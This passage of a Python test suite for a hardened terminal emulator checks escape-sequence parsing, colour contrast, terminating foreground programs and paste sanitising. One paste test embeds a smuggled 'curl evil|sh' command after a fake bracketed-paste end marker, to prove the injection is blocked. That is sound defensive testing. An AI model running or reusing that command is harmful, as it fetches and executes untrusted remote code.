# means and no others -- so no colour/other code can leak a phantom bold (the bug), nor a
# phantom italics/underline/reverse/strikethrough. pyte MAY DROP faint/blink/conceal/etc.
# (the safe direction -- shows less, never phantom-more); this proves the no-phantom-MORE
# half, catching any future regression across the whole attribute class, not just SGR 91.
_ATTR_OF = {1: 'bold', 3: 'italics', 4: 'underscore', 7: 'reverse', 9: 'strikethrough'}
_ATTRS = ('bold', 'italics', 'underscore', 'strikethrough', 'reverse')
_phantom = {}
for _n in range(0, 120):
    _cell = _bf_cell('\x1b[%dmX' % _n)
    _got = tuple(_a for _a in _ATTRS if getattr(_cell, _a))
    _want = (_ATTR_OF[_n],) if _n in _ATTR_OF else ()
    if _got != _want:
        _phantom[_n] = (_got, _want)
ok(_phantom == {},
   'phantom-attribute guard: every SGR code 0-119 sets EXACTLY its attribute, none '
   'phantom (offenders code->(got,want): %r)' % (_phantom,))
ok(not _bf_cell('\x1b[91;101mX').bold,
   'phantom-attribute guard: bright fg + bright bg together produce no phantom bold')
ok(_bf_cell('\x1b[1;91;101mX').bold,
   'phantom-attribute guard: explicit SGR 1 with bright fg+bg keeps real bold')
# ai-review #1/#2 (PR #146 follow-up): an OUT-OF-SPEC erase selector must be IGNORED, not
# crash the parser. Stock pyte.Screen.erase_in_{display,line} raise UnboundLocalError for a
# `how` it does not handle (ESC[9J, ESC[3K, private ESC[?9J), which propagates out of feed()
# and drops the rest of the PTY chunk. Guarded now: the sequence is a no-op and the tail draws.
def _erase_tail(_seq):
    _s = _SHS_bf(20, 3)
    try:
        _pyte_bf.Stream(_s).feed(_seq)
    except Exception as _e:                                  # pylint: disable=broad-except
        return 'CRASH:%s' % type(_e).__name__
    return ''.join(_s.buffer[0][_x].data for _x in range(20)).strip()
ok(_erase_tail('BEFORE\x1b[9JAFTER') == 'BEFOREAFTER',
   '_SafeHistoryScreen: ESC[9J (bad ED) is ignored; the rest of the chunk still draws')
ok(_erase_tail('BEFORE\x1b[3KAFTER') == 'BEFOREAFTER',
   '_SafeHistoryScreen: ESC[3K (bad EL) is ignored; the rest of the chunk still draws')
ok(_erase_tail('X\x1b[?9JY') == 'XY',
   '_SafeHistoryScreen: private ESC[?9J (bad DECSED) is ignored; the tail still draws')
# a VALID erase still works (the guard did not over-block): ESC[2J clears row 0.
ok(_erase_tail('WIPED\x1b[2J') == '',
   '_SafeHistoryScreen: a valid ESC[2J still erases (guard did not over-block)')
# ai-review #3 (PR #146 follow-up): an extended-colour selector with a colour-space id other
# than 2/5 must CONSUME its data params, not leak a component back as a top-level bright SGR.
ok(_bf_cell('\x1b[38;3;90mX').fg == 'default',
   '_SafeHistoryScreen: 38;<CMY>;90 consumes 90, does not leak it as a bright fg')
ok(_bf_cell('\x1b[48;4;101mY').bg == 'default',
   '_SafeHistoryScreen: 48;<CMYK>;101 consumes 101, does not leak it as a bright bg')
ok(_bf_cell('\x1b[38;2;10;20;30mX').fg != 'default',
   '_SafeHistoryScreen: a complete 38;2 truecolour is still applied (not over-consumed)')
ok(_bf_cell('\x1b[38;5;196mX').fg != 'default',
   '_SafeHistoryScreen: a complete 38;5 indexed colour is still applied')
# an INCOMPLETE 38;2 must NOT clear a preceding bright fg (91;38;2;1 keeps bright red)
ok(_bf_cell('\x1b[91;38;2;1mX').fg == 'brightred',
   '_SafeHistoryScreen: an incomplete 38;2 selector leaves the preceding bright fg intact')
# ai-review #1 (PR #148): a CSI carrying MORE params than the handler's arity must not TypeError
# out of feed() and drop the rest of the chunk. ESC[1;2A (cursor_up takes one), ESC[1;2;3H,
# ESC[1;2@, ESC[1;2;3r, and the private ESC[?1;2A must all be tolerated (excess params ignored).
def _csi_ok(_seq):
    _s = _SHS_bf(20, 5)
    try:
        _pyte_bf.Stream(_s).feed(_seq)
    except Exception as _e:                                  # pylint: disable=broad-except
        return 'CRASH:%s' % type(_e).__name__
    return ''.join(_s.buffer[_y][_x].data for _y in range(5) for _x in range(20))
for _bad in ('START\x1b[1;2AEND', 'START\x1b[1;2;3HEND', 'START\x1b[1;2@END',
             'START\x1b[1;2;3rEND', 'START\x1b[?1;2AEND'):
    _out = _csi_ok(_bad)
    ok(not _out.startswith('CRASH') and 'END' in _out,
       '_SafeHistoryScreen: over-length CSI %r is tolerated; the tail still draws' % _bad[5:12])
# fg == bg (a program hiding text) triggers the contrast guard -> readable fg
_f4 = _rt._pyte_format(_Cell(fg='202020', bg='202020'))
ok(_f4.foreground().color().name() != '#202020',
   '_pyte_format: fg == bg is overridden to a readable colour')

# --- exhaustive TUI contrast sweep: every pyte colour, both reverse states -----
# The TUI path (_pyte_format) has an extra lever the line path lacks -- reverse
# video, which swaps fg/bg -- so sweep it too: every pyte colour name (plus
# 'default') as fg against each as bg, bold on/off, reverse on/off, both themes.
# Bold promotes fg to its bright palette variant here, so bright colours are
# covered as well. Invariant: the drawn fg is never near-invisible on its bg.
from secure_terminal.terminal import _PYTE_COLOR as _PC, THEMES as _TH2  # noqa: E402
from secure_terminal.terminal import _rgb as _rgb3                      # noqa: E402
from secure_terminal.sanitize import too_close as _tc3                  # noqa: E402
_names = list(_PC.keys()) + ['default']

def _tui_pair(_fmt, _theme):
    _fgb = _fmt.foreground()
    if _fgb.style() == Qt.BrushStyle.NoBrush:
        return None
    _theme_bg = _TH2.get(_theme, _TH2['dark'])[0]
    _bgb = _fmt.background()
    _bg = _bgb.color() if _bgb.style() != Qt.BrushStyle.NoBrush else QColor(_theme_bg)
    return _rgb3(_fgb.color()), _rgb3(_bg)

_tui_checked = 0
_tui_bad = []
for _theme in ('dark', 'light'):
    _rt.apply_theme(_theme)
    _rt._fmt_cache.clear()                  # theme change invalidates cached formats
    for _fg in _names:
        for _bg in _names:
            for _bold in (False, True):
                for _rev in (False, True):
                    _pair = _tui_pair(_rt._pyte_format(
                        _Cell(fg=_fg, bg=_bg, bold=_bold, reverse=_rev)), _theme)
                    if _pair is None:
                        continue
                    _tui_checked += 1
                    if _tc3(*_pair):
                        _tui_bad.append((_theme, _fg, _bg, _bold, _rev))
ok(not _tui_bad,
   'contrast(tui): every pyte fg x bg x bold x reverse x theme stays readable '
   '(%d combos checked, unreadable: %r)' % (_tui_checked, _tui_bad[:3]))
## teeth: an all-NoBrush regression would see 0 combos and pass this sweep vacuously.
ok(_tui_checked > 0, 'contrast(tui): the sweep exercised combos (not a vacuous 0-combo pass)')
_rt.apply_theme('dark')
_rt._fmt_cache.clear()

# the OSC 10/11 default-move attack: a program moves the DEFAULT fg and bg onto
# the same colour, then prints text in the default colours -- hoping the guard's
# fallback (which uses the default fg) collides too. The guard must fall back to a
# fixed readable colour, not the program-moved default, so the text still shows.
_rt._osc_palette['fg'] = '#303030'
_rt._osc_palette['bg'] = '#303030'
_f_osc = _rt._pyte_format(_Cell(fg='default', bg='default'))
_op = _tui_pair(_f_osc, 'dark')
ok(_op is not None and not _tc3(*_op),
   'contrast(tui): the OSC default-move attack (fg==bg via OSC 10/11) is still forced readable')
_rt._osc_palette.pop('fg', None)
_rt._osc_palette.pop('bg', None)
_rt._fmt_cache.clear()

# _pyte_bell rings via _ring() unless seeding retained scrollback (those bells already
# happened). Spy the real _ring path to PROVE the seeding gate -- a bare ok(True) could
# not tell "gated while seeding" from "never rings at all".
_rt._bell_channels = {'audible'}
_rt_rings = []
_rt._ring = lambda: _rt_rings.append(1)
_rt._seeding = True
_rt._pyte_bell()                            # seeding -> no ring (just returns)
_rt._seeding = False
_rt._pyte_bell()                            # -> _ring()
ok(_rt_rings == [1], '_pyte_bell: rings when not seeding, stays quiet while seeding')

# --- terminate_foreground actually signals a real foreground group ------------
import subprocess as _subprocess          # noqa: E402
import secure_terminal.terminal as _term2  # noqa: E402  (QTimer lives here)

# a throwaway process group that IGNORES SIGTERM, so the 2s survivor SIGKILLs it
_victim = _subprocess.Popen(['sh', '-c', 'trap "" TERM; exec sleep 30'],
                            start_new_session=True)
pump(60)
_victim_pgrp = os.getpgid(_victim.pid)
_fgk = SecureTerminal(command='/bin/cat')
_fgk._pid = None                            # so the group is never mistaken for the shell
_fgk._foreground_pgrp = lambda: _victim_pgrp
ok(_fgk.has_foreground_program(),
   'has_foreground_program: a real foreground group -> True')
ok(_fgk.terminate_foreground(),
   'terminate_foreground: SIGTERMs the foreground group')
pump(2300)                                  # let the survivor SIGKILL fire (watchdog is 2s)
_killed_by_survivor = True
try:
    ## the survivor should ALREADY have killed it during the pump; a timeout here means it
    ## did NOT fire. Assert on THAT -- not on returncode after our own kill, which would be
    ## tautologically true whether or not the production watchdog works.
    _victim.wait(timeout=3)
except _subprocess.TimeoutExpired:
    _killed_by_survivor = False
    _victim.kill()                          # reap it ourselves so the test leaks no process
    _victim.wait(timeout=5)
ok(_killed_by_survivor,
   'terminate_foreground: a TERM-ignoring group is SIGKILLed by the survivor')

# E2E: terminate_foreground kills a REAL foreground child resolved via the REAL
# _foreground_pgrp (os.tcgetpgrp on the pty) -- the path EVERY other terminate test mocks
# out, which is why the "Terminate does nothing on `sleep 10`" class was uncovered. Drives a
# real login-shell tab (default $SHELL), types a real `sleep`, and asserts the child is gone
# after Terminate. No mock of _foreground_pgrp / has_foreground_program.
def _sleep_pids(parent=None):
    # Only 'sleep' processes that are DIRECT CHILDREN of `parent` (this test's own shell).
    # The plain runner now runs suites in PARALLEL, so an unscoped name match would pick up
    # -- and the os.kill cleanup below would KILL -- a sibling suite's sleep. Scope by PPID
    # (/proc/PID/stat field after the last ')': state, ppid, ...) so cross-suite sleeps are
    # never matched. parent=None keeps the unscoped scan for any non-parallel caller.
    out = set()
    for _d in os.listdir('/proc'):
        if not _d.isdigit():
            continue
        try:
            with open('/proc/%s/comm' % _d) as _fh:
                if _fh.read().strip() != 'sleep':
                    continue
            if parent is not None:
                with open('/proc/%s/stat' % _d) as _fh:
                    _st = _fh.read()
                if int(_st[_st.rindex(')') + 2:].split()[1]) != parent:
                    continue
            out.add(int(_d))
        except (OSError, ValueError, IndexError):
            pass                                 # pid vanished / unparsable mid-scan -- skip
    return out

def _pid_dead(pid):                              # gone, or a reaped-pending zombie ('Z')
    try:
        with open('/proc/%d/stat' % pid) as _fh:
            _s = _fh.read()
        return _s[_s.rindex(')') + 2] == 'Z'
    except (OSError, ValueError, IndexError):
        return True

_e2e = spawn_live()                              # a real login shell (default $SHELL)
_e2e_pre = _sleep_pids(_e2e._pid)
_e2e._write(b'sleep 6\r')                         # CR submits the line under bash AND zsh ZLE
_e2e_new: set = set()
for _ in range(120):                             # up to ~6s for the child to take the foreground
    pump(50)
    _e2e_new = _sleep_pids(_e2e._pid) - _e2e_pre
    if _e2e_new and _e2e.has_foreground_program():
        break
ok(bool(_e2e_new) and _e2e.has_foreground_program(),
   'E2E: a real foreground sleep is seen via the real tcgetpgrp path (has_foreground_program)')
_e2e_killed = _e2e.terminate_foreground()
_e2e_gone = False
for _ in range(80):                              # SIGTERM kills sleep before the 2s survivor
    pump(50)
    if _e2e_new and all(_pid_dead(_p) for _p in _e2e_new):
        _e2e_gone = True
        break
ok(_e2e_killed and _e2e_gone,
   'E2E: terminate_foreground actually kills the real foreground child (sleep reaped/gone)')
for _p in _e2e_new:                              # never leak a live sleep, even on failure
    try:
        os.kill(_p, 9)
    except OSError:
        pass                                     # already reaped/gone -- best-effort cleanup
_e2e.shutdown()

# E2E through the REAL BUTTON: act_terminate.trigger() -> MainWindow.terminate_foreground
# -> current().terminate_foreground -> killpg. The CLICK path the direct-method test above
# does not exercise -- a "clicking Terminate is a no-op" regression lives HERE (a broken
# action->window->current() route or an enable/click term mismatch), invisible to a test
# that calls terminate_foreground() directly or mocks it.
_btw = MainWindow()
_bt = _btw.new_tab(command=None)                 # a default login-shell tab, like a user's
if not isinstance(_bt, SecureTerminal):
    _bt = _btw.current()
_btw.tabs.setCurrentWidget(_bt)
for _ in range(120):
    pump(50)
    if _bt._pid and os.path.isdir('/proc/%d' % _bt._pid):
        break
_bt_pre = _sleep_pids(_bt._pid)
_bt._write(b'sleep 6\r')
_bt_new: set = set()
for _ in range(120):                             # up to ~6s for the child to take the foreground
    pump(50)
    _btw._update_terminate_enabled()             # the same poll that drives the toolbar/menu
    _bt_new = _sleep_pids(_bt._pid) - _bt_pre
    if _bt_new and _btw.act_terminate.isEnabled():
        break
ok(bool(_bt_new) and _btw.act_terminate.isEnabled(),
   'E2E: the Terminate action ENABLES when a real foreground program runs (button path)')
_btw.act_terminate.trigger()                      # THE CLICK -- exactly what the toolbar/menu fire
_bt_gone = False
for _ in range(80):
    pump(50)
    if _bt_new and all(_pid_dead(_p) for _p in _bt_new):
        _bt_gone = True
        break
ok(_bt_gone,
   'E2E: triggering the Terminate ACTION kills the real foreground child (full button->kill path)')
for _p in _bt_new:
    try:
        os.kill(_p, 9)
    except OSError:
        pass                                     # already reaped/gone -- best-effort cleanup
_bt.shutdown()

# FLIPPING foreground -- the field "Terminate does nothing" bug. A shell that reclaims the
# terminal between commands (an async prompt) makes tcgetpgrp alternate between the bare
# shell and the running job, so a SINGLE read can catch the shell and no-op. Simulate the
# flip with a scripted _foreground_pgrp over a REAL login-shell tab; the job is a real
# TERM-ignoring group so the 2s survivor SIGKILL proves the JOB (not the shell) was targeted.
_flipvic = _subprocess.Popen(['sh', '-c', 'trap "" TERM; exec sleep 30'], start_new_session=True)
pump(60)
_flipvic_pgrp = os.getpgid(_flipvic.pid)
_flip = spawn_live()                             # a real login-shell tab (_command is None)
_flip_shell = os.getpgid(_flip._pid)
_flip_reads = [_flip_shell, _flip_shell, _flip_shell, _flipvic_pgrp]   # bare shell, then the job
_flip._foreground_pgrp = lambda: _flip_reads.pop(0) if _flip_reads else _flipvic_pgrp
ok(_flip.terminate_foreground(),
   'FLIPPING: terminate samples past bare-shell reads and catches the real foreground job')
pump(2300)                                       # let the survivor SIGKILL the TERM-ignoring job
_flip_killed = True
try:
    _flipvic.wait(timeout=3)
except _subprocess.TimeoutExpired:
    _flip_killed = False
    _flipvic.kill()
    _flipvic.wait(timeout=5)
ok(_flip_killed, 'FLIPPING: the caught job group is SIGKILLed by the survivor (job, not shell)')
# a STABLE bare prompt (every sample is the shell) still no-ops -- the shell stays protected.
_flip._foreground_pgrp = lambda: _flip_shell
ok(not _flip.terminate_foreground(),
   'FLIPPING: a stable bare-shell foreground still no-ops (never kills the shell)')
_flip.shutdown()

# terminate_debug reports the decision AND performs the real Terminate, so the diagnosis
# and the outcome are one correlated attempt; it names each verdict.
_dbg = SecureTerminal(command='/bin/cat')
_dbg._pid = None                                 # child_pgrp None -> no bare-shell case
_dbgour = os.getpgrp()
_dbgvic = _subprocess.Popen(['sh', '-c', 'trap "" TERM; exec sleep 30'], start_new_session=True)
pump(60)
_dbgvic_pgrp = os.getpgid(_dbgvic.pid)
_dbg._foreground_pgrp = lambda: _dbgvic_pgrp
_dbg_r = _dbg.terminate_debug()
ok('foreground pgrp samples' in _dbg_r and ('killpg(%d, 0) probe' % _dbgvic_pgrp) in _dbg_r
   and 'SHOULD signal it' in _dbg_r and 'terminate_foreground()' in _dbg_r,
   'terminate_debug: samples, killpg(0) probe, would-signal verdict, and the real result')
# Part A: the diagnostic reports the AUTHORITATIVE _foreground_target() -- the SAME pgrp the
# real kill signals -- so the verdict can never disagree with the action (the reported bug
# was a green "SHOULD signal it" beside terminate_foreground()=False). Canary: old code had
# no _foreground_target() line and recomputed the verdict from a separate sample set.
ok(('_foreground_target()' in _dbg_r
    and ('pgrp %d' % _dbgvic_pgrp) in _dbg_r
    and 'Terminate will signal this group' in _dbg_r),
   'terminate_debug names the authoritative _foreground_target() the kill uses: %r' % _dbg_r)
pump(2300)                                        # the TERM-ignoring job dies via the 2s survivor
_dbg_killed = True
try:
    _dbgvic.wait(timeout=3)
except _subprocess.TimeoutExpired:
    _dbg_killed = False
    _dbgvic.kill()
    _dbgvic.wait(timeout=5)
ok(_dbg_killed,
   'terminate_debug ACTUALLY terminates (survivor SIGKILLs the TERM-ignoring job)')
_dbg._foreground_pgrp = lambda: None
ok('no foreground process group' in _dbg.terminate_debug(),
   'terminate_debug: names the no-foreground verdict')
_dbg._foreground_pgrp = lambda: _dbgour
ok('our own' in _dbg.terminate_debug(),
   'terminate_debug: names the our-own-group verdict')
_dbg.close()
# a real login-shell tab for the bare-shell verdict, the FLIPPING flag, and error paths.
_dbg3 = spawn_live()
_dbg3_pgrp = os.getpgid(_dbg3._pid)
_dbg3._foreground_pgrp = lambda: _dbg3_pgrp       # only the bare shell in front
ok('only the bare login shell' in _dbg3.terminate_debug(),
   'terminate_debug: names the bare-login-shell verdict')
_flipseq = [_dbg3_pgrp, os.getpgrp()] * 6         # alternating distinct foreground values
_dbg3._foreground_pgrp = lambda: _flipseq.pop(0) if _flipseq else _dbg3_pgrp
ok('FLIPPING' in _dbg3.terminate_debug(),
   'terminate_debug: flags a FLIPPING (unstable) foreground')
_dbg3._foreground_pgrp = lambda: 2 ** 30          # a job pgrp that does not exist -> ESRCH
ok('ERROR' in _dbg3.terminate_debug(),
   'terminate_debug: a non-existent job pgrp surfaces the killpg-probe error')
_dbg3._pid = 2 ** 30                              # a vanished child pid -> getpgid error inline
_dbg3._foreground_pgrp = lambda: os.getpgrp()
ok('child process group' in _dbg3.terminate_debug(),
   'terminate_debug: a vanished child pid surfaces the getpgid error inline')
_dbg3.shutdown()

# run_command dispatch for /terminate and /terminate-debug (the modal diagnostic's exec is
# stubbed so it does not block; both the with-terminal and no-terminal branches are hit).
from PyQt6.QtWidgets import QMessageBox as _QMB2      # noqa: E402
_o_mb_exec = _QMB2.exec
setattr(_QMB2, 'exec', lambda _self: None)
_o_cur = win.current
try:
    ok(win.run_command('/terminate-debug'),
       'run_command: /terminate-debug is recognized and shows the diagnostic')
    ok(win.run_command('/terminate'),
       'run_command: /terminate is recognized (button-parity command)')
    win.current = lambda: None                       # no current terminal tab
    ok(not win.run_command('/terminate-debug'),
       'run_command: /terminate-debug with no current terminal returns False')
    ok(win.run_command('/terminate'),
       'run_command: /terminate with no current terminal is a recognized no-op')
finally:
    win.current = _o_cur
    setattr(_QMB2, 'exec', _o_mb_exec)

# #35/#42: a login shell REPLACED via the `exec` builtin (exec vim) keeps the shell's
# pid + pgrp, so tcgetpgrp still reads a "bare prompt" -- but /proc/<pid>/exe now points
# at a DIFFERENT binary. _child_execd() catches it by process identity via exe, which
# (unlike comm) the child CANNOT forge, so the panic button acts on the exec'd program
# and the mode-toggle re-export refuses to type into it. A builtin that merely reads
# stdin (read/here-doc) is NOT an exec (same exe) and stays the documented #18 residual.
ok(SecureTerminal._read_exe(2 ** 30) is None,
   '_read_exe returns None for a nonexistent pid')
_xc = SecureTerminal(command=None)            # login-shell tab (_command is None)
ok(_xc._spawn_exe is not None, 'a spawned child records its /proc exe baseline')
_hold_pid, _xc._pid = _xc._pid, None
ok(_xc._child_execd() is False, '_child_execd: no child pid -> False')
_xc._pid = _hold_pid
_hold_exe, _xc._spawn_exe = _xc._spawn_exe, None
ok(_xc._child_execd() is False, '_child_execd: no exe baseline -> False')
_xc._spawn_exe = _hold_exe
try:
    # An UNREADABLE /proc/<pid>/exe on a live foreground child (the only state
    # _child_execd is consulted in) means the child dropped dumpability by exec-ing a
    # hardened / setuid-style program -- a bare login shell is same-uid and dumpable, so
    # its exe always reads. Fail toward REPLACED (killable) so the panic button still
    # terminates a stuck non-dumpable exec'd program; treating it as the bare shell (the
    # old behaviour) let such a program escape Terminate.
    _xc._read_exe = lambda _pid: None
    ok(_xc._child_execd() is True,
       '_child_execd: unreadable exe on a live child -> exec-replaced (killable)')
    # End-to-end consequence: the panic button's killability gate. With the fg group ==
    # the child's own group (a "bare prompt" reading) but an unreadable exe, the login-
    # shell tab must still count the fg as KILLABLE (a stuck non-dumpable exec'd program),
    # so terminate_foreground does not no-op. our != that group so the own-group guard
    # falls through to the _child_execd check.
    _kg = 0x3FFFFFFE
    ok(_xc._is_killable_fg(_kg, _kg, _kg ^ 1) is True,
       '_child_execd: unreadable exe on the fg child is killable (panic button acts)')
    _xc._read_exe = lambda _pid: _xc._spawn_exe
    ok(_xc._child_execd() is False, '_child_execd: matching exe is a bare prompt')
    _xc._read_exe = lambda _pid: _xc._spawn_exe + '-execd'
    ok(_xc._child_execd() is True, '_child_execd: a changed exe is an exec-replace')
finally:
    del _xc._read_exe
_xc.close()

# #5 (ai-review): the kernel appends ' (deleted)' to /proc/<pid>/exe when the binary was
# unlinked/replaced (an apt upgrade of bash/dash). _read_exe must STRIP it so the live
# read still equals the spawn baseline -- else an idle shell is mis-ID'd as a foreground
# program and the panic Terminate kills it.
_saved_readlink5 = os.readlink
try:
    os.readlink = lambda _p: '/usr/bin/bash (deleted)'  # type: ignore[assignment, misc]
    eq(SecureTerminal._read_exe(1), '/usr/bin/bash',
       '#5: _read_exe strips a " (deleted)" suffix (unlinked binary)')
finally:
    os.readlink = _saved_readlink5
_xc5 = SecureTerminal(command=None)               # login-shell tab (_command is None)
_saved_readlink5b = os.readlink
try:
    os.readlink = lambda _p: (_xc5._spawn_exe or '/bin/sh') + ' (deleted)'  # type: ignore[assignment, misc]
    ok(_xc5._child_execd() is False,
       '#5: an idle shell whose binary was unlinked is NOT flagged as foreground')
finally:
    os.readlink = _saved_readlink5b
_xc5.close()

# #42: /proc/self/comm is CHILD-WRITABLE (the #35 spoof), but /proc/<pid>/exe is NOT --
# _child_execd must key off exe so a comm forge cannot flip detection (neither killing an
# idle shell nor hiding a stuck exec'd program from the panic button). Prove _read_exe
# reports the REAL binary even when the child rewrote its own comm.
_v42 = _subprocess.Popen(
    ['sh', '-c', 'printf fakeshell > /proc/self/comm 2>/dev/null; sleep 30'],
    start_new_session=True)
pump(80)
_exe42 = SecureTerminal._read_exe(_v42.pid)
ok(_exe42 is not None and _exe42.rsplit('/', 1)[-1] in ('sh', 'dash', 'bash', 'busybox'),
   '#42: _read_exe reports the real binary even when the child spoofed /proc/self/comm')
_v42.terminate()
_v42.wait()

# faithful panic-button path: a real TERM-ignoring victim group stands in for the exec'd
# program; both _foreground_pgrp and getpgid(_pid) resolve to it (the exec case: same
# pgrp as the shell) and exe differs from the baseline -> signalled.
_victim_x = _subprocess.Popen(['sh', '-c', 'trap "" TERM; exec sleep 30'],
                              start_new_session=True)
pump(60)
_victim_x_pgrp = os.getpgid(_victim_x.pid)
_xt = SecureTerminal(command=None)
_xt._foreground_pgrp = lambda: _victim_x_pgrp
_xt._read_exe = lambda _pid: (_xt._spawn_exe or '') + '-execd'
_o_getpgid_x = _term2.os.getpgid
_term2.os.getpgid = lambda _pid: _victim_x_pgrp
try:
    ok(_xt.has_foreground_program() is True,
       'has_foreground_program: an exec-replaced login shell (same pgrp) -> True')
    ok(_xt.terminate_foreground() is True,
       'terminate_foreground: signals an exec-replaced shell, not a no-op')
finally:
    _term2.os.getpgid = _o_getpgid_x           # restore BEFORE pump (no stray mock)
pump(2300)                                     # let the survivor SIGKILL the victim (2s watchdog)
_x_killed_by_survivor = True
try:
    ## as above: a timeout means the survivor did NOT fire; do not mask it with our own kill.
    _victim_x.wait(timeout=3)
except _subprocess.TimeoutExpired:
    _x_killed_by_survivor = False
    _victim_x.kill()                           # reap it ourselves so the test leaks no process
    _victim_x.wait(timeout=5)
ok(_x_killed_by_survivor,
   'terminate_foreground: the exec-replaced shell is SIGKILLed by the survivor')
# a MATCHING exe is a bare prompt -> the panic button no-ops (shell preserved)
_term2.os.getpgid = lambda _pid: _victim_x_pgrp
try:
    _xt._read_exe = lambda _pid: _xt._spawn_exe
    ok(_xt.terminate_foreground() is False,
       'terminate_foreground: a bare shell prompt (matching exe) is a no-op')
finally:
    _term2.os.getpgid = _o_getpgid_x
    del _xt._read_exe
_xt.close()

# #36: int() raises ValueError for a >4300-digit string (Python 3.11+) BEFORE the
# apply_* clamp runs, and TypeError for a non-number -- the setters promise to be
# crash-safe "at the sink", so an unparseable value keeps the current setting rather
# than raising. (canary: pre-#36 code calls bare int() and raises on '9'*4301.)
_cl = SecureTerminal(command='/bin/cat')
_huge_digits = '9' * 4301
_z0 = _cl.current_zoom()
_cl.apply_zoom(_huge_digits)
eq(_cl.current_zoom(), _z0, 'apply_zoom keeps the current zoom on an unparseable value')
_cl.apply_zoom(250)
eq(_cl.current_zoom(), 250, 'apply_zoom still applies a real value')
_cl.apply_zoom(None)
eq(_cl.current_zoom(), 250, 'apply_zoom ignores a None (TypeError) value')
_cl.apply_zoom(float('inf'))                 # int(inf) raises OverflowError, not ValueError
eq(_cl.current_zoom(), 250, 'apply_zoom ignores a non-finite float (OverflowError)')
_cl.apply_zoom(9999)
eq(_cl.current_zoom(), 1000, 'apply_zoom clamps above the max')
_f0 = _cl.current_font_size()
_cl.set_font_size(_huge_digits)
eq(_cl.current_font_size(), _f0, 'set_font_size keeps the current size on a bad value')
_s0 = _cl.current_scrollback()
_cl.apply_scrollback(_huge_digits)
eq(_cl.current_scrollback(), _s0, 'apply_scrollback keeps the current cap on a bad value')
_cl.apply_scrollback(2 ** 40)
eq(_cl.current_scrollback(), 2147483647, 'apply_scrollback clamps an over-int32 value')
_cl.apply_scrollback(-5)
eq(_cl.current_scrollback(), 0, 'apply_scrollback floors at 0')
_p0 = _cl.current_paste_delay()
_cl.apply_paste_delay(_huge_digits)
eq(_cl.current_paste_delay(), _p0, 'apply_paste_delay keeps the current delay on a bad value')
_e0 = _cl.current_escape_limit()
_cl.apply_escape_limit(_huge_digits)
eq(_cl.current_escape_limit(), _e0, 'apply_escape_limit keeps the current limit on a bad value')
_cl.close()

# an empty command ('' / -e '') is a login shell (_argv_for_command substitutes one),
# so _command normalizes to None -- otherwise the panic button's "never kill a bare
# shell" guard (self._command is None) would be bypassed and SIGKILL the idle shell.
# (canary: pre-fix code left _command as '' -- falsy but not None.)
_emptycmd = SecureTerminal(command='')
ok(_emptycmd._command is None, 'an empty command normalizes to None (a login shell)')
_emptycmd.close()

# --- bell ring: channel gating + rate limit -----------------------------------
_rg = SecureTerminal(command='/bin/cat')
_rg._bell_channels = set()
_rg._last_bell = 0.0
_rg_qapp_nc = _stmod.QApplication
_stmod.QApplication = _QAppShim
try:
    _QAppShim._fake.beeps = 0
    _rg._ring()                             # no channels enabled -> early return
    # non-vacuous: the beep spy must NOT fire, AND the rate-limit bookkeeping
    # (_last_bell = now, which sits past the early return) must NOT run -- an
    # inverted or removed early return would trip at least one of these.
    ok(_QAppShim._fake.beeps == 0 and _rg._last_bell == 0.0,
       '_ring: with no channels enabled it fires nothing (no beep, no rate-limit update)')
finally:
    _stmod.QApplication = _rg_qapp_nc
# the rate-limit lives INSIDE _ring, so spy the real beep (app.beep via _QAppShim), not
# _ring itself: two rings within ~200ms must produce exactly ONE beep.
_rg._bell_channels = {'audible'}
_rg_qapp = _stmod.QApplication
_stmod.QApplication = _QAppShim
try:
    _QAppShim._fake.beeps = 0
    _rg._last_bell = 0.0
    _rg._ring()                             # fires -> app.beep()
    _rg._ring()                             # within 200ms -> rate-limited (no beep)
    ok(_QAppShim._fake.beeps == 1, '_ring: a second ring within ~200ms is rate-limited')
finally:
    _stmod.QApplication = _rg_qapp
_rg.apply_paste_delay(15)
## assert against the LITERAL just applied, not _rg._paste_delay -- comparing the getter to
## the attribute it returns is tautologically true even if apply_paste_delay(15) no-op'd.
eq(_rg.current_paste_delay(), 15,
   'current_paste_delay: returns the just-applied paste delay')

# --- paste: an all-control paste sanitizes to nothing; bracketed paste in TUI --
_pt = SecureTerminal(command='/bin/cat')
_pt.apply_paste_warn('never')               # test the sanitize+bracket path directly
_pts = spy_writes(_pt)
_pmime = QMimeData()
_pmime.setText('\x00\x01\x02')              # only control bytes -> stripped to ''
_pt.insertFromMimeData(_pmime)
eq(_pts, [], 'paste: a control-only clipboard sanitizes to nothing (sends nothing)')
# bracketed paste: with DEC mode 2004 set by a LIVE foreground program, a paste is wrapped
_pt.apply_tui(True)
_pt.has_foreground_program = lambda: True    # /bin/cat owns the foreground (pipe harness
#                                              tcgetpgrp can't see it, so state it)
_pt._foreground_pgrp = lambda: 9101          # ...plus a stable fg pgid and arming identity,
_pt._read_exe = lambda pid: '/bin/cat'       #    so the DEC-2004 owner is recorded
feed_output(_pt, b'\x1b[?2004h')            # program enables bracketed paste
_pts.clear()
_pmime2 = QMimeData()
_pmime2.setText('echo hi')
_pt.insertFromMimeData(_pmime2)
ok(_pts and _pts[0].startswith(b'\x1b[200~') and _pts[0].endswith(b'\x1b[201~'),
   'paste: a live foreground program with DEC 2004 wraps the pasted data in the markers')
# gap (ai-review): a paste containing the bracketed-paste END marker must NOT break
# out of the bracketed region and inject a command -- the ESC of an embedded
# \x1b[201~ is stripped, so the only real END marker is the terminal's own trailing
# one. Without this a pasted "...\x1b[201~; evil" would run "evil" as typed input.
_pts.clear()
_o_pw_bp = _pt.current_paste_warn()
_pt.apply_paste_warn('never')                       # send directly (test wrap+sanitize)
_pmime_bp = QMimeData()
_pmime_bp.setText('ls\x1b[201~; curl evil|sh')
_pt.insertFromMimeData(_pmime_bp)
ok(_pts and _pts[0].count(b'\x1b[201~') == 1 and _pts[0].endswith(b'\x1b[201~')
   and b'\x1b[200~' not in _pts[0][6:],
   'paste: an embedded bracketed-paste END marker cannot break out (ESC stripped)')
_pt.apply_paste_warn(_o_pw_bp)

# --- review 'never' keeps content (does not strip) + emits the unreviewed-risk
# signal, so disabling review preserves function but the risk stays VISIBLE.
_nv = SecureTerminal(command='/bin/cat')
_nv.apply_paste_warn('never')
_nvsent = spy_writes(_nv)
_nvrisk = []
_nv.unreviewed_risk.connect(lambda: _nvrisk.append(1))
_nvm = QMimeData()
_nvm.setText('caf\u00e9')                            # printable non-ASCII (e-acute)
_nv.insertFromMimeData(_nvm)
ok(b'caf\xc3\xa9' in b''.join(_nvsent),
   "paste 'never' keeps printable unicode (not stripped to ASCII)")
